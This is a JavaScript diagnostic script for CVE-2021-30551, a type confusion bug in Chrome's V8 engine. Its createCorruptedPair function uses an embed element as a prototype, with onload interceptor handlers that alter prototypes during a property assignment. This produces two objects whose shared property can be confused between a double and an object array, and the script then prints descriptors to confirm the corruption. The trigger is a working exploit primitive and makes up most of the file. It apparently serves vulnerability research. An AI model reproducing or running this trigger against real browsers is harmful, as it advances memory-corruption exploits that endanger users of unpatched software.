// CVE-2021-30551 diagnostics: did the interceptor handlers run inside the
// assignment, and what descriptors do the two objects end up with?
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S3 ERR ' + m); return false; };

var firedInside = 0, inAssign = false;

createCorruptedPair = (proto, value_1, value_2) => {
  setPropertyViaEmbed = (object, value, handler) => {
    const embed = document.createElement('embed');
    embed.onload = handler;
    embed.type = 'text/html';
    Object.setPrototypeOf(proto, embed);
    document.body.appendChild(embed);
    inAssign = true;
    object.corrupted_prop = value;
    inAssign = false;
    embed.remove();
  }
  const object_1 = { __proto__: proto };
  object_1.regular_prop = 1;
  setPropertyViaEmbed(object_1, value_2, () => {
    if (inAssign) firedInside++;
    Object.setPrototypeOf(proto, null);
    object_1.corrupted_prop = value_1;
  });
  const object_2 = { __proto__: proto };
  object_2.regular_prop = 1;
  setPropertyViaEmbed(object_2, value_2, () => {
    if (inAssign) firedInside++;
    Object.setPrototypeOf(proto, null);
    object_2.corrupted_prop = value_1;
    object_1.regular_prop = 1.1;
  });
  return [object_1, object_2];
}

double_arr = [1.1];
obj_arr = [double_arr, {}];
proto1 = {};
const [object_1, object_2] = createCorruptedPair(proto1, 1.1, obj_arr);
print('S3 firedInside=' + firedInside);
try { print('S3 names1=[' + Object.getOwnPropertyNames(object_1).join(',') + ']'); } catch (e) { print('S3 names1 threw ' + e.name); }
try { print('S3 names2=[' + Object.getOwnPropertyNames(object_2).join(',') + ']'); } catch (e) { print('S3 names2 threw ' + e.name); }
try { var d1 = Object.getOwnPropertyDescriptor(object_1, 'corrupted_prop'); print('S3 desc1 t=' + typeof d1.value + ' isArr=' + Array.isArray(d1.value) + ' w=' + d1.writable + ' e=' + d1.enumerable); } catch (e) { print('S3 desc1 threw ' + e.name); }
try { var d2 = Object.getOwnPropertyDescriptor(object_2, 'corrupted_prop'); print('S3 desc2 t=' + typeof d2.value + ' isArr=' + Array.isArray(d2.value) + ' w=' + d2.writable + ' e=' + d2.enumerable); } catch (e) { print('S3 desc2 threw ' + e.name); }
try { print('S3 t1=' + typeof object_1.corrupted_prop + ' t2=' + typeof object_2.corrupted_prop); } catch (e) { print('S3 type threw ' + e.name); }
print('S3 done');
